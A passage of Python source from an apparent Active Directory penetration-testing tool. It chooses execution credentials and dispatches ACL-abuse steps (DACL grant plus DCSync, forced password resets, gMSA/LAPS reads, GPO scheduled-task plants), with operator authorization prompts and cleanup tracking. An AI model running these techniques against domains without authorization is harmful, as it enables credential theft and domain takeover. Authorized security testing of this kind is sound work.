            from adscan_internal.services.engagement_scope import (  # noqa: PLC0415
                asset_refusal_line,
            )
            from adscan_internal.services.engagement_scope_principals import (  # noqa: PLC0415
                actor_scope_refusal,
            )

            typed_refusal = actor_scope_refusal(
                shell, domain=domain, username=stored, rung="typed account"
            )
            if typed_refusal is not None:
                print_warning(asset_refusal_line("This step", str(stored), typed_refusal))
                return None, SCOPE_EXCLUDED_PRINCIPALS_ONLY_TAG
            print_info_debug(
                f"[exec-user] Manual username matched credentials: {mark_sensitive(stored, 'user')}"
            )
            chosen = _normalize_account(stored)
            _set_exec_user_memo(shell, memo_key, chosen)
            return chosen, "manual_selection"
        print_info_debug(
            f"[exec-user] Selected candidate: {mark_sensitive(candidates[idx], 'user')}"
        )
        chosen = _normalize_account(str(candidates[idx]))
        _set_exec_user_memo(shell, memo_key, chosen)
        return chosen, "interactive_selection"

    return _normalize_account(candidates[0]), "fallback_stored_credential"


def _resolve_execution_user_with_source(
    shell: Any,
    *,
    domain: str,
    context_username: str | None,
    summary: dict[str, Any],
    from_label: str | None,
    from_node_kind: str | None = None,
    host: str | None = None,
    max_options: int = 20,
    strict_source: bool = False,
    relation: str | None = None,
    exclude_principals: Iterable[str] | None = None,
) -> tuple[str | None, str]:
    """Resolve AND interactively select the execution user for a step to EXECUTE.

    The execution seam: it computes the source-faithful candidate set via the
    pure :func:`resolve_execution_candidates` and then routes it through the ONE
    interactive picker :func:`select_execution_user` (single candidate auto-
    selects; multiple prompt once, memoized per run; non-interactive auto-
    resolves). Read-only callers (readiness / actionability / the ownership gate)
    must call :func:`resolve_execution_candidates` directly, never this — so
    merely annotating the path list never prompts.
    """
    candidates, source_tag = resolve_execution_candidates(
        shell,
        domain=domain,
        context_username=context_username,
        summary=summary,
        from_label=from_label,
        from_node_kind=from_node_kind,
        host=host,
        strict_source=strict_source,
        relation=relation,
        exclude_principals=exclude_principals,
    )
    return select_execution_user(
        shell,
        domain=domain,
        candidates=candidates,
        source_tag=source_tag,
        from_label=from_label,
        relation=relation,
        max_options=max_options,
    )


def resolve_execution_user(
    shell: Any,
    *,
    domain: str,
    context_username: str | None,
    summary: dict[str, Any],
    from_label: str | None,
    from_node_kind: str | None = None,
    host: str | None = None,
    max_options: int = 20,
    strict_source: bool = False,
    relation: str | None = None,
    exclude_principals: Iterable[str] | None = None,
) -> str | None:
    """Resolve an execution user for a step to EXECUTE (interactive selection).

    Pass ``host`` for a NETWORK-authenticating step so principals already denied
    a network logon on that host are deprioritized (see
    :func:`_resolve_execution_user_with_source`). Omit it for TGT/AS-REQ/
    scoped-ticket flows. Pass ``strict_source=True`` from the ownership-gate
    predicate to forbid the "any stored credential" fallback. Pass ``relation`` so
    the carried-context decision is edge-kind-aware (post-ex carry-forward vs
    control/delegation own-source). This is the EXECUTION path and may prompt
    (once, memoized); a read-only caller uses :func:`resolve_execution_candidates`.
    """
    exec_username, _ = _resolve_execution_user_with_source(
        shell,
        domain=domain,
        context_username=context_username,
        summary=summary,
        from_label=from_label,
        from_node_kind=from_node_kind,
        host=host,
        max_options=max_options,
        strict_source=strict_source,
        relation=relation,
        exclude_principals=exclude_principals,
    )
    return exec_username


def resolve_exec_password(
    shell: Any,
    *,
    domain: str,
    username: str,
    context_username: str | None,
    context_password: str | None,
) -> str | None:
    """Resolve a password/hash for ``username`` without mismatching context creds."""
    normalized_user = _normalize_account(username)
    if not normalized_user:
        return None
    normalized_context_user = _normalize_account(context_username or "")
    if (
        context_password
        and normalized_context_user
        and normalized_user == normalized_context_user
    ):
        return context_password
    return _resolve_domain_password(shell, domain, normalized_user)


@dataclass(frozen=True, slots=True)
class AceStepContext:
    domain: str
    relation: str
    from_label: str
    to_label: str
    exec_username: str
    exec_password: str
    target_domain: str
    target_kind: str
    target_enabled: bool | None
    target_sam_or_label: str
    # ``"true"`` only when the resolved actor is an account local to a host's SAM
    # (a local Administrator recovered on a member server); ``"false"`` for a
    # domain principal or a scoped-ticket ccache. Never inferred from the account
    # name — carried verbatim from the step-execution actor SSOT so a host-read
    # step (DCSync/DumpLSA) logs on with the correct authority.
    islocal: str = "false"
    # Which material source the step-execution actor SSOT resolved this actor from
    # (an ``ACTOR_SOURCE_*`` token). Carried so the executor can record, per route,
    # whether the step ran with the route's own lineage or borrowed material (a route
    # never proves itself with another route's ticket or machine account).
    actor_source: str = ""
    # RBCD chain coordination: when an AddMember/write-to-group step feeds a
    # downstream AllowedToAct whose trustee is this group, the member to add must
    # be an owned SPN-bearing account (the one the AllowedToAct will mint as) —
    # resolved once via the shared helper so both steps agree. None = default
    # behaviour (no downstream RBCD coordination).
    member_to_add: str | None = None
    # Tombstoned (AD Recycle Bin) target: the object is deleted and must be
    # reanimated before the ACE technique runs — mirrors target_enabled→enable-first.
    # target_enabled is derived from the tombstone's PRESERVED userAccountControl, so
    # the existing enable-first check then handles a restored-but-disabled account.
    target_tombstoned: bool = False
    target_deleted_dn: str | None = None
    # objectSid of the target — preserved across AD Recycle Bin deletion, so it is
    # the unambiguous key for resolving the real tombstone DN when target_deleted_dn
    # is absent (cached/merged graph node). msDS-LastKnownRDN is the clean RDN.
    target_sid: str | None = None
    target_last_known_rdn: str | None = None
    # ``adminCount=1``: the object is protected by AdminSDHolder. SDProp
    # rewrites its DACL from AdminSDHolder within the hour, removing a delegated
    # right the author used, so undoing a change on it needs an account that
    # holds the right on its own (the cleanup account).
    target_protected: bool = False
    # Tier 0 from directory data: the stamped privilege tier, or ``adminCount``.
    # Decides which account effect a membership change on a group produces.
    target_tier0: bool = False
    # The object's distinguished name from directory data (OU, container).
    target_dn: str | None = None


ACL_ACE_RELATIONS: set[str] = {
    "genericall",
    "genericwrite",
    "writeaccountrestrictions",
    "forcechangepassword",
    "addself",
    "addmember",
    "readgmsapassword",
    "readlapspassword",
    "writedacl",
    "writeowner",
    "owns",
    "writespn",
    "dcsync",
    # AddKeyCredentialLink grants exactly the msDS-KeyCredentialLink write →
    # Shadow Credentials (the ONLY valid primitive for this edge). Routed to the
    # existing shadow-creds path with forced_method="shadow".
    "addkeycredentiallink",
    # AllExtendedRights (null-GUID ControlAccess) is the SOLE edge on many paths
    # (SharpHound emits the specific ForceChangePassword/DCSync/ReadLAPSPassword
    # edges from DIFFERENT ACEs). Remapped by target class to the concrete
    # extended-right it confers (see execute_ace_step). NOT a write (no shadow-creds).
    "allextendedrights",
}


def describe_ace_relation_support(
    relation: str,
    target_kind: str,
) -> tuple[bool, str | None]:
    """Return whether an ACE relation is supported for a target object type.

    This is used to prevent "false supported" cases where the relationship
    exists in BloodHound (and the action name is mapped), but ADscan does not
    implement an exploitation path for the specific target object type.

    Args:
        relation: ACE/ACL relation to evaluate.
        target_kind: Target object type.

    Returns:
        Tuple of (supported, reason). If supported is True, reason is None.
    """
    relation = relation.strip().lower()
    target_kind = target_kind.strip()
    target_kind_norm = target_kind.lower()

    if relation == "genericall":
        # GenericAll implies WriteDACL + WriteOwner, so on a Domain head it can
        # be exploited through the DCSync-via-DACL pipeline (add DS-Replication
        # ACEs, then DCSync). On other supported objects it routes to the
        # standard control-object handlers. On a GPO it routes to the Immediate
        # Scheduled Task plant (SYSTEM code-exec on every linked host).
        if target_kind_norm in {"user", "computer", "ou", "group", "domain", "gpo"}:
            return True, None
        return (
            False,
            f"GenericAll exploitation is not implemented for target type {target_kind}.",
        )

    if relation == "genericwrite":
        # GenericWrite allows property writes but NOT DACL modification, so it
        # cannot be turned into DCSync on a Domain head. Keep it scoped to
        # objects where a property-write primitive yields takeover. A GPO is in
        # scope: writing the SYSVOL Machine half plus the versionNumber /
        # gPCMachineExtensionNames attributes is enough to plant an Immediate
        # Scheduled Task (no DACL modification needed).
        if target_kind_norm in {"user", "computer", "group", "gpo"}:
            return True, None
        if target_kind_norm == "ou":
            # GenericWrite is READ_CONTROL + WRITE_PROPERTY + validated writes:
            # no WRITE_DAC, so it cannot add the inheritable ACE OU inheritance
            # abuse needs. On an OU it can write gPLink (link a Group Policy
            # object), a technique ADscan does not implement.
            return (
                False,
                (
                    "GenericWrite on an organizational unit does not grant DACL "
                    "modification; linking a Group Policy object to it (gPLink) is "
                    "not automated."
                ),
            )
        if target_kind_norm == "domain":
            return (
                False,
                (
                    "GenericWrite on a Domain object does not grant DACL modification, "
                    "so DCSync is not reachable through this edge."
                ),
            )
        return (
            False,
            f"GenericWrite exploitation is not implemented for target type {target_kind}.",
        )

    if relation == "owns":
        if target_kind_norm in {"user", "computer", "ou", "group", "domain"}:
            return True, None
        return (
            False,
            f"Owns exploitation is not implemented for target type {target_kind}.",
        )

    if relation == "writeaccountrestrictions":
        if target_kind_norm == "computer":
            return True, None
        return (
            False,
            f"WriteAccountRestrictions exploitation is only implemented for Computer targets (got {target_kind}).",
        )

    if relation == "writedacl":
        if target_kind_norm == "gpo":
            # WriteDACL on a GPO only lets the holder grant itself write; it must
            # then edit the GPO to plant the task, a grant-then-edit chain that
            # is not automated. Declaring it unsupported (consistent with
            # WriteOwner on a GPO) is honest: granting the ACE alone proves no
            # control of the policy. The GenericAll / GenericWrite edge to the
            # same GPO is the executed path.
            return (
                False,
                (
                    "WriteDACL on a Group Policy object needs a grant-then-edit chain "
                    "(grant write, then plant the task) that is not automated; the "
                    "GenericAll or GenericWrite edge to the same GPO is executed instead."
                ),
            )
        if target_kind_norm in {"user", "group", "domain", "computer", "ou"}:
            return True, None
        # A container, a certificate object or any other kind: a self-grant
        # there proves no control ADscan then exercises.
        return (
            False,
            f"WriteDACL exploitation is not implemented for target type {target_kind}.",
        )

    if relation == "writeowner":
        if target_kind_norm in {"user", "group"}:
            return True, None
        if target_kind_norm == "gpo":
            return (
                False,
                (
                    "WriteOwner on a Group Policy object needs an ownership-then-grant-then-edit "
                    "chain that is not automated; the GenericAll or GenericWrite edge to the same "
                    "GPO is executed instead."
                ),
            )
        return (
            False,
            f"WriteOwner exploitation is only implemented for User/Group targets (got {target_kind}).",
        )

    if relation == "writespn":
        if target_kind_norm in {"user", "computer"}:
            return True, None
        return (
            False,
            f"WriteSPN exploitation is only implemented for User/Computer targets (got {target_kind}).",
        )

    # Default: assume supported (the executor may still fail at runtime).
    return True, None


def describe_ace_step_support(context: AceStepContext) -> tuple[bool, str | None]:
    """Return whether an ACE step is supported for the given context."""
    return describe_ace_relation_support(
        context.relation,
        context.target_kind,
    )


def build_ace_step_context(
    shell: Any,
    domain: str,
    *,
    relation: str,
    summary: dict[str, Any],
    from_label: str,
    to_label: str,
    context_username: str | None,
    context_password: str | None,
    member_to_add: str | None = None,
    strict_source: bool = False,
    steps: list[dict[str, Any]] | None = None,
    step_index: int | None = None,
) -> AceStepContext | None:
    """Build an ACE execution context for a given step (best-effort).

    ``member_to_add`` (RBCD coordination) overrides the group-membership default
    when a downstream AllowedToAct needs a specific owned SPN-bearing member.
    ``strict_source=True`` (the ownership-gate predicate) forbids resolving the
    actor from the "any stored credential" fallback, so the context is built ONLY
    when the step's real SOURCE principal is controlled.

    The acting principal + secret are resolved through the ONE step-execution
    actor SSOT (:func:`resolve_step_execution_actor`), so a host-execution-read
    step (DCSync / DumpLSA / …) no longer aborts on a missing source-owned member
    when a scoped ticket, an owned machine account, or a carried foothold serves
    it. ``steps`` + ``step_index`` (1-based) supply the chain context that lets a
    carry-forward step inherit a proven prior foothold; absent, the host-read
    ladder still resolves the ticket / machine-account / source-owned rungs.
    """
    from_node = get_node_by_label(shell, domain, label=from_label)
    to_node = get_node_by_label(shell, domain, label=to_label)

    # Lazy import to avoid a module-load cycle: attack_path_execution imports this
    # module at module scope, so the SSOT it owns is resolved at call time.
    from adscan_internal.cli.attack_path_execution import (  # noqa: PLC0415
        resolve_step_execution_actor,
    )

    actor = resolve_step_execution_actor(
        shell,
        domain=domain,
        relation=relation,
        from_label=from_label,
        to_label=to_label,
        summary=summary,
        context_username=context_username,
        context_password=context_password,
        steps=steps,
        step_index=step_index,
        strict_source=strict_source,
        interactive=True,
    )
    if actor is None or not actor.username or not actor.secret:
        marked_domain = mark_sensitive(domain, "domain")
        marked_from = markup_object_label(from_label)
        marked_to = markup_object_label(to_label)
        print_info_debug(
            "[ace-context] No usable execution actor: "
            f"relation={mark_sensitive(relation, 'detail')} domain={marked_domain} "
            f"from={marked_from} to={marked_to} "
            f"context_username={'set' if context_username else 'unset'} "
            f"applies_to_users={summary.get('applies_to_users')!r} "
            f"from_node_kind={mark_sensitive(_node_kind(from_node), 'detail')} "
            f"actor_source={mark_sensitive(actor.source if actor else 'none', 'detail')}"
        )
        return None

    exec_username = actor.username
    password = actor.secret
    exec_islocal = actor.islocal

    target_domain = _node_domain(to_node) or domain
    target_kind = _node_kind(to_node)
    target_enabled, target_enabled_source = _infer_target_enabled(
        shell,
        domain=target_domain,
        target_kind=target_kind,
        to_node=to_node,
        to_label=to_label,
    )
    target_sam_or_label = _node_sam_or_label(to_node, to_label)
    _target_props = _node_props(to_node)
    target_tombstoned = bool(_target_props.get("tombstoned"))
    target_deleted_dn = (
        str(_target_props.get("deleted_dn") or "").strip() or None
        if target_tombstoned
        else None
    )
    target_sid = _node_object_sid(to_node)
    target_last_known_rdn = (
        str(_target_props.get("last_known_rdn") or "").strip() or None
    )
    target_protected = bool(_target_props.get("admincount"))
    from adscan_internal.services.account_effect_gate import (  # noqa: PLC0415
        node_is_tier0 as _node_is_tier0,
    )

    target_tier0 = _node_is_tier0(to_node)
    target_dn = str(_target_props.get("distinguishedname") or "").strip() or None
    marked_domain = mark_sensitive(domain, "domain")
    marked_from = markup_object_label(from_label)
    marked_to = markup_object_label(to_label)
    marked_user = mark_sensitive(exec_username, "user")
    print_info_debug(
        "[ace-context] Built execution context: "
        f"relation={mark_sensitive(relation, 'detail')} domain={marked_domain} "
        f"from={marked_from} to={marked_to} exec_user={marked_user} "
        f"actor_source={mark_sensitive(actor.source, 'detail')} "
        f"islocal={mark_sensitive(exec_islocal, 'detail')} "
        f"target_kind={mark_sensitive(target_kind, 'detail')} "
        f"target_domain={mark_sensitive(target_domain, 'domain')} "
        f"target_enabled={mark_sensitive(str(target_enabled), 'detail')} "
        f"target_enabled_source={mark_sensitive(target_enabled_source, 'detail')}"
    )

    return AceStepContext(
        domain=domain,
        relation=relation,
        from_label=from_label,
        to_label=to_label,
        exec_username=exec_username,
        exec_password=password,
        target_domain=target_domain,
        target_kind=target_kind,
        target_enabled=target_enabled,
        target_sam_or_label=target_sam_or_label,
        islocal=exec_islocal,
        actor_source=str(actor.source or ""),
        member_to_add=member_to_add,
        target_tombstoned=target_tombstoned,
        target_deleted_dn=target_deleted_dn,
        target_sid=target_sid,
        target_last_known_rdn=target_last_known_rdn,
        target_protected=target_protected,
        target_tier0=target_tier0,
        target_dn=target_dn,
    )


def _execute_genericall_domain_dcsync(
    shell: Any,
    context: AceStepContext,
) -> bool:
    """Exploit GenericAll on a Domain head as WriteDACL → DCSync.

    GenericAll implies WriteDACL, so the canonical exploitation against a
    Domain object is to grant DS-Replication-Get-Changes / -All ACEs to the
    executing principal (DACL mutation) and then trigger DCSync. Both stages
    are run from this single handler so the attack-path step that ends at the
    Domain head reaches Domain Compromise without requiring the operator to
    chain a separate WriteDACL edge.

    The handler reuses the existing primitives (`exploit_write_dacl` for the
    DACL grant, `dcsync` for replication) - no new exploitation logic lives
    here, only orchestration and UX.
    """
    marked_target = mark_sensitive(context.target_sam_or_label, "domain")
    marked_user = mark_sensitive(context.exec_username, "user")
    print_system_change_warning(
        title="[bold yellow]Tier-0 Operation: GenericAll on Domain (WriteDACL + DCSync)[/bold yellow]",
        summary=(
            f"Technique: GenericAll on Domain head ({marked_target})\n"
            f"Execution user: {marked_user}"
        ),
        planned_changes=[
            "Grant DS-Replication-Get-Changes and DS-Replication-Get-Changes-All ACEs"
            " on the domain head via native LDAP DACL mutation.",
            "Trigger DCSync to extract domain credential material (krbtgt, DA accounts).",
        ],
        impact_notes=[
            "DACL mutation is logged by domain controllers and by EDR products monitoring"
            " replication ACE grants.",
            "DCSync traffic is visible to SIEM rules monitoring DRSUAPI GetNCChanges calls.",
            "Added replication ACEs will be removed on session teardown via the environment"
            " change ledger.",
        ],
        cleanup_notes=[
            "Added DS-Replication ACEs are tracked and removed automatically.",
            "Verify cleanup completed in the environment change ledger before ending the engagement.",
        ],
        authorization_note=(
            "This reaches Domain Compromise. Only continue if you are authorized"
            " to fully compromise this domain."
        ),
    )
    if not _prompt_events.ask_as("ace_step_execution.execute_genericall_domain_dcsync", Confirm.ask)(
        "Proceed with WriteDACL + DCSync execution?",
        default=False,
    ):
        print_warning("GenericAll on Domain execution cancelled by operator.")
        return False

    grant_ok = shell.exploit_write_dacl(
        context.domain,
        context.exec_username,
        context.exec_password,
        context.target_sam_or_label,
        context.target_domain,
        "domain",
        followup_after=False,
    )
    if not grant_ok:
        print_warning(
            "Failed to grant DCSync rights via DACL mutation; aborting DCSync stage."
        )
        return False

    # The replication ACEs are recorded by the DACL write seam itself
    # (``run_exploit_write_dacl``), with the trustee SID the cleanup verifies.
    print_info(
        f"[{BRAND_COLORS['success']}]DCSync rights granted.[/{BRAND_COLORS['success']}]"
        " Triggering domain replication..."
    )
    return bool(
        shell.dcsync(
            context.domain,
            context.exec_username,
            context.exec_password,
            context.target_domain,
        )
    )


def _dispatch_gpo_immediate_task(shell: Any, context: AceStepContext) -> bool:
    """Dispatch a GenericAll/GenericWrite→GPO step to the plant helper.

    Resolves the target GPO node's distinguishedName / objectId from the
    workspace attack graph (the unambiguous keys the shell helper matches the
    writable-GPO candidate on), then delegates to the non-interactive,
    single-target shell helper. Falls back to the node label when the
    identifiers are absent (merged/cached nodes).
    """
    to_node = get_node_by_label(shell, context.domain, label=context.to_label)
    props = _node_props(to_node)
    node = to_node if isinstance(to_node, dict) else {}
    target_dn = str(
        node.get("distinguishedname")
        or node.get("distinguished_name")
        or props.get("distinguishedname")
        or props.get("distinguished_name")
        or ""
    ).strip()
    target_object_id = str(
        node.get("objectId")
        or node.get("objectid")
        or props.get("objectid")
        or props.get("objectId")
        or ""
    ).strip()

    helper = getattr(shell, "exploit_gpo_immediate_task_for_step", None)
    if not callable(helper):
        print_warning(
            "GPO Immediate Scheduled Task execution helper is unavailable in "
            "this shell context."
        )
        return False
    return bool(
        helper(
            context,
            target_dn=target_dn or None,
            target_object_id=target_object_id or None,
        )
    )


def execute_ace_step(shell: Any, *, context: AceStepContext) -> bool | None:
    """Execute an ACL/ACE relationship step using the best available primitive.

    Note:
        Most underlying exploit routines are interactive and do not return a
        simple True/False. The higher-level caller should set the active-step
        context and update the edge status to "attempted" before invoking this.
        Any downstream credential additions will typically mark the step as
        success via the active-step mechanism.
    """
    relation = context.relation.strip().lower()
    set_last_execution_outcome(shell, None)
    record_ace_step_failure_reason(shell, None)
    setattr(shell, "_last_ace_unproven_outcome", None)
    if relation not in ACL_ACE_RELATIONS:
        return None

    marked_to = markup_object_label(context.to_label)

    target_kind = context.target_kind.strip().lower()

    if relation == "allextendedrights":
        # AllExtendedRights = an ACE granting ControlAccess with a NULL ObjectType
        # GUID (ALL extended / control-access rights). It is a distinct permission
        # bit from WriteProperty, so it does NOT grant the msDS-KeyCredentialLink
        # write (Shadow Credentials — empirically ACCESS_DENIED / LDAP 50) nor any
        # attribute READ (gMSA password). It confers the object's extended rights,
        # which — mirroring SharpHound's ACLProcessor per-target branching — reduce
        # to ONE concrete abuse per target class. Remap to that supported technique
        # and fall through to its branch (pure dispatch — no duplicated exploit code):
        #   user     -> ForceChangePassword (User-Force-Change-Password)
        #   domain   -> DCSync (Get-Changes + Get-Changes-All)
        #   computer -> ReadLAPSPassword (SharpHound only emits a computer
        #               AllExtendedRights edge when LAPS is present, so never a dead-end)
        _all_ext_remap = {
            "user": "forcechangepassword",
            "domain": "dcsync",
            "computer": "readlapspassword",
        }
        effective_relation = _all_ext_remap.get(target_kind)
        if effective_relation is None:
            print_warning(
                f"AllExtendedRights on a '{target_kind}' target has no supported "
                "extended-right abuse (only user, computer, and domain are actionable)."
            )
            return _ace_step_failed(
                shell,
                f"AllExtendedRights on a '{target_kind}' target has no supported "
                "extended-right abuse",
            )
        print_info_debug(
            f"ace allextendedrights -> {effective_relation} "
            f"(target_kind={target_kind})"
        )
        relation = effective_relation

    if relation in _SINGLE_TECHNIQUE_RELATIONS and _chained_technique_refused(
        shell, relation, context
    ):
        return None

    # The one declared exception to "a step runs even when its material is
    # held" (founder decision 2026-11-26): a step whose purpose is to obtain the
    # account this assessment runs as is refused with
    # ``assessment_start_credential`` (mapped, not performed). Checked after the
    # policy refusals, so a policy exclusion stays the reason when it applies.
    if _refuse_takeover_of_start_account(shell, relation=relation, context=context):
        return None

    if relation == "dcsync":
        # The acting principal + secret arrive PRE-RESOLVED from the step-execution
        # actor SSOT (build_ace_step_context). DCSync is a host-execution READ
        # (Set B), so that SSOT already tried, in proof-specificity order, a scoped
        # cifs/<dc> ServiceTicket (SPNJack / relay-RBCD, impersonating a privileged
        # user), an owned <dc>$ machine account, and the source-owned principal —
        # each alias-aware to the DC host. Re-running that lookup here is redundant
        # (it was dead code: this branch is unreachable when the context builder
        # aborts, and now the builder never aborts a ticketed DCSync).
        result = shell.dcsync(
            context.domain, context.exec_username, context.exec_password
        )
        # Edge semantics: DCSync → Domain means "compromise the domain by
        # replicating its secrets". Success requires either the krbtgt
        # secret (full domain compromise via Golden Ticket material) or at
        # least one Tier-0 account (Administrator RID 500, Domain/Schema/
        # Enterprise Admins). Extracting only standard accounts means the
        # replication ran but did not deliver what this edge promises, so
        # the edge is marked failed. ``None`` signals an aborted run
        # (missing context, transport failure) - also failed.
        if not isinstance(result, dict):
            return _ace_step_failed(
                shell,
                "DCSync replication did not run (missing execution context or a "
                "DRSUAPI transport failure — dynamic RPC 49152-65535 may be filtered)",
            )
        if result.get("krbtgt") or int(result.get("tier0_count", 0)) >= 1:
            return True
        if result.get("vantage_unreachable"):
            # The replication port range never answered from this network
            # position, so nothing about the acting principal's RIGHTS was
            # tested. Saying it "lacks replication rights" here would assert
            # the opposite of what the directory read proved, and that wrong
            # cause is what gets recorded against the step. The client-facing
            # declaration is persisted by the dump seam that observed the
            # silence (SSOT: adscan_core.reporting.vantage_coverage).
            #
            # Record the cause as a NETWORK/vantage gap through the reason-code
            # SSOT, so the report and the web CTEM read "not reachable from this
            # vantage point" rather than "rejected" (Exposure-Validation: a
            # filtered dynamic-RPC range is never a defensive control). Stamped
            # on the active step's edge; the caller's later status write merges
            # these notes, keeping the reason.
            from adscan_core.reporting.attack_step_reason_codes import (  # noqa: PLC0415
                REASON_CODE_KEY,
                ReasonCode,
            )
            from adscan_internal.services.attack_graph_runtime_service import (  # noqa: PLC0415
                update_active_step_status,
            )

            update_active_step_status(
                shell,
                domain=context.domain,
                status="attempted",
                notes={
                    REASON_CODE_KEY: ReasonCode.TARGET_UNREACHABLE.value,
                    "reason": "drsuapi_dynamic_rpc_unreachable",
                },
            )
            return _ace_step_failed(
                shell,
                "DCSync could not be exercised from this network position: the "
                "DRSUAPI dynamic RPC range (49152-65535) did not answer. The "
                "replication rights themselves were read from the directory and "
                "stand; only the attempt was impossible from here",
            )
        if result.get("auth_rejected"):
            # The domain controller refused the sign-in before the replication
            # interface was bound (a ticket it could not accept, a rejected
            # secret). No replication was requested, so the acting principal's
            # replication rights were never tested: recording "lacks replication
            # rights" here would state the opposite of what was observed. The
            # cause is an authentication failure, with the status the domain
            # controller returned.
            from adscan_core.reporting.attack_step_reason_codes import (  # noqa: PLC0415
                REASON_CODE_KEY,
                ReasonCode,
            )
            from adscan_internal.services.attack_graph_runtime_service import (  # noqa: PLC0415
                update_active_step_status,
            )

            detail = str(result.get("auth_rejection_detail") or "").strip()
            update_active_step_status(
                shell,
                domain=context.domain,
                status="attempted",
                notes={
                    REASON_CODE_KEY: ReasonCode.AUTH_FAILED.value,
                    "reason": "dcsync_sign_in_rejected",
                    "auth_rejection_detail": detail,
                },
            )
            return _ace_step_failed(
                shell,
                "DCSync did not run: the domain controller rejected the sign-in as "
                f"{context.exec_username}"
                + (f" ({detail})" if detail else "")
                + " before any replication was requested. The acting principal's "
                "replication rights were not tested",
            )
        if int(result.get("total", 0) or 0) == 0 and result.get("failure_class") != "access_denied":
            # Nothing came back and the domain controller did not answer
            # "replication denied": the cause is not established, so the step
            # must not assert a rights problem either.
            return _ace_step_failed(
                shell,
                "DCSync returned no account and the cause was not determined: the "
                "domain controller did not report a replication-rights refusal",
            )
        return _ace_step_failed(
            shell,
            "DCSync replicated but returned no Tier-0 secret (no krbtgt / RID-500 / "
            "Domain-Admins account) — the acting principal lacks replication rights "
            "on this domain",
        )

    if relation == "readgmsapassword":
        from_domain = (
            context.from_label.rsplit("@", 1)[-1].strip().lower()
            if "@" in context.from_label
            else context.domain
        )

        # Pre-execution structural warning: if the source group is in a different
        # domain than the target gMSA, this edge may be blocked at runtime.
        # Domain Local groups (GROUP_TYPE_RESOURCE_GROUP | SECURITY_ENABLED = -2147483644)
        # are resource-domain scoped; membership via ForeignSecurityPrincipal in DomainB
        # does NOT grant effective read rights on a gMSA object stored in DomainA.
        # The graph edge is present because the group SID appears in msDS-GroupMSAMembership
        # on the gMSA, but that SID resolves to a Domain Local group in a different domain.
        if (
            from_domain
            and context.target_domain
            and from_domain != context.target_domain.lower()
        ):
            print_warning(
                f"[dim]Pre-execution check:[/dim] the ReadGMSAPassword source "
                f"({markup_object_label(context.from_label)}) is in [bold]{from_domain}[/bold] "
                f"but the gMSA is in [bold]{context.target_domain}[/bold]. "
                "If the source group is Domain Local, this edge is structurally not effective - "
                "the SID appears in msDS-GroupMSAMembership but Domain Local scope does not "
                "grant cross-domain gMSA read rights. The attempt will proceed, "
                "but expect <no read permissions>."
            )

        return shell.exploit_gmsa_account(
            context.domain,
            context.exec_username,
            context.exec_password,
            context.target_sam_or_label,
            context.target_domain,
            prompt_for_user_privs_after=False,
            group_domain=from_domain,
        )

    if relation == "readlapspassword":
        # LAPS helper expects a host identifier (prefer FQDN).
        target_host = resolve_netexec_target_for_node_label(
            shell, context.domain, node_label=context.to_label
        )
        if not target_host:
            base = context.target_sam_or_label.rstrip("$")
            target_host = f"{base}.{context.target_domain}".lower()
            marked_target = mark_sensitive(target_host, "hostname")
            print_info_verbose(
                f"Resolved LAPS target via fallback (samAccountName -> FQDN): {marked_target}"
            )
        return shell.exploit_laps_password(
            context.domain,
            context.exec_username,
            context.exec_password,
            target_host,
            context.target_domain,
            prompt_for_user_privs_after=False,
        )

    if relation == "forcechangepassword":
        from adscan_internal.services.destructive_action_policy import (  # noqa: PLC0415
            is_machine_account_name,
        )
        from adscan_internal.services.password_reset_target import (  # noqa: PLC0415
            password_reset_verdict,
        )

        # SAFETY HARD-BLOCK (defense-in-depth; the un-bypassable guard lives in
        # ``run_exploit_force_change_password``). A ForceChangePassword against an
        # account a running system depends on (a computer, krbtgt, a managed
        # service account, an Entra ID sync account) cannot be undone, so ADscan
        # refuses it in EVERY mode before any warning or prompt. The target is
        # resolved to its graph node (by the step's own label first) so the
        # classifier reads structural signals, not just the name.
        effective_target_kind = (
            "computer"
            if is_machine_account_name(context.target_sam_or_label)
            or is_machine_account_name(context.to_label)
            else target_kind
        )
        destructive_verdict = password_reset_verdict(
            shell,
            domain=context.target_domain,
            account=context.target_sam_or_label,
            target_kind=effective_target_kind,
            label=context.to_label,
        )
        if destructive_verdict.hard_blocked:
            print_warning(
                "ForceChangePassword not executed for safety: "
                f"{destructive_verdict.client_safe_reason}"
            )
            set_last_execution_outcome(
                shell,
                {
                    "key": "step_blocked_for_safety",
                    "relation": "forcechangepassword",
                    "blocked_kind": "dangerous_destructive",
                    "reason": destructive_verdict.client_safe_reason,
                },
            )
            return False

        marked_from = mark_sensitive(context.exec_username, "user")
        # The scan policy decides: a policy that does not consent to this write
        # by default is told why it matters (the consent seam's own answer).
        from adscan_internal.services.directory_change_consent import (  # noqa: PLC0415
            directory_change_consent_default,
        )
        from adscan_internal.services.password_reset_target import (  # noqa: PLC0415
            held_secret_for_account,
        )

        # The reset runs even when the session already holds the target's
        # credential: the step validates the avenue, and a held previous secret
        # only makes the reset undoable (the choke point records it so the exit
        # cleanup puts the previous password back).
        previous_secret_held = (
            held_secret_for_account(
                shell,
                domain=context.target_domain,
                account=context.target_sam_or_label,
            )
            is not None
        )
        # The policy gate lives at the choke point too; asking here first keeps
        # a refused reset from being reported as a failed step, and keeps the
        # disruptive-change warning from describing a reset that will not run.
        if _chained_technique_refused(shell, "forcechangepassword", context):
            return None
        audit_context = (
            ""
            if directory_change_consent_default(shell, check_id="step:forcechangepassword")
            else " This is particularly disruptive on a real environment."
        )
        if previous_secret_held:
            reset_impact = (
                "The previous password is held, so ADscan puts it back during cleanup."
            )
            reset_cleanup = (
                "ADscan restores the previous password at cleanup and confirms it by signing in with it."
            )
        else:
            reset_impact = (
                "Password reset is irreversible: the original password cannot be recovered."
            )
            reset_cleanup = (
                "Coordinate with the client to reset the password to a known value after the engagement."
            )
        print_system_change_warning(
            title="[bold yellow]Disruptive Operation: ForceChangePassword[/bold yellow]",
            summary=(
                f"Execution user: {marked_from}\nTarget user: {marked_to}"
                f"{audit_context}"
            ),
            planned_changes=[
                "Reset the target user's domain password immediately.",
                "Store the new credential in ADscan for follow-up path execution.",
            ],
            impact_notes=[
                "This invalidates the target user's current password immediately.",
                "Active sessions and services using this account will lose access.",
                reset_impact,
            ],
            cleanup_notes=[reset_cleanup],
            authorization_note=(
                "Only continue if you are explicitly authorized to reset this credential during the engagement."
            ),
        )
        # The consent gate lives in the ForceChangePassword choke point
        # (``run_exploit_force_change_password`` in ``exploits.py``), which every
        # entry point funnels through and which owns the mode-dependent default
        # (CTF auto-executes, audit auto-skips) plus the computer hard-block. The
        # panel above is the operator-facing context for that single gate; a
        # second consent prompt here would be a redundant gate with its own drift
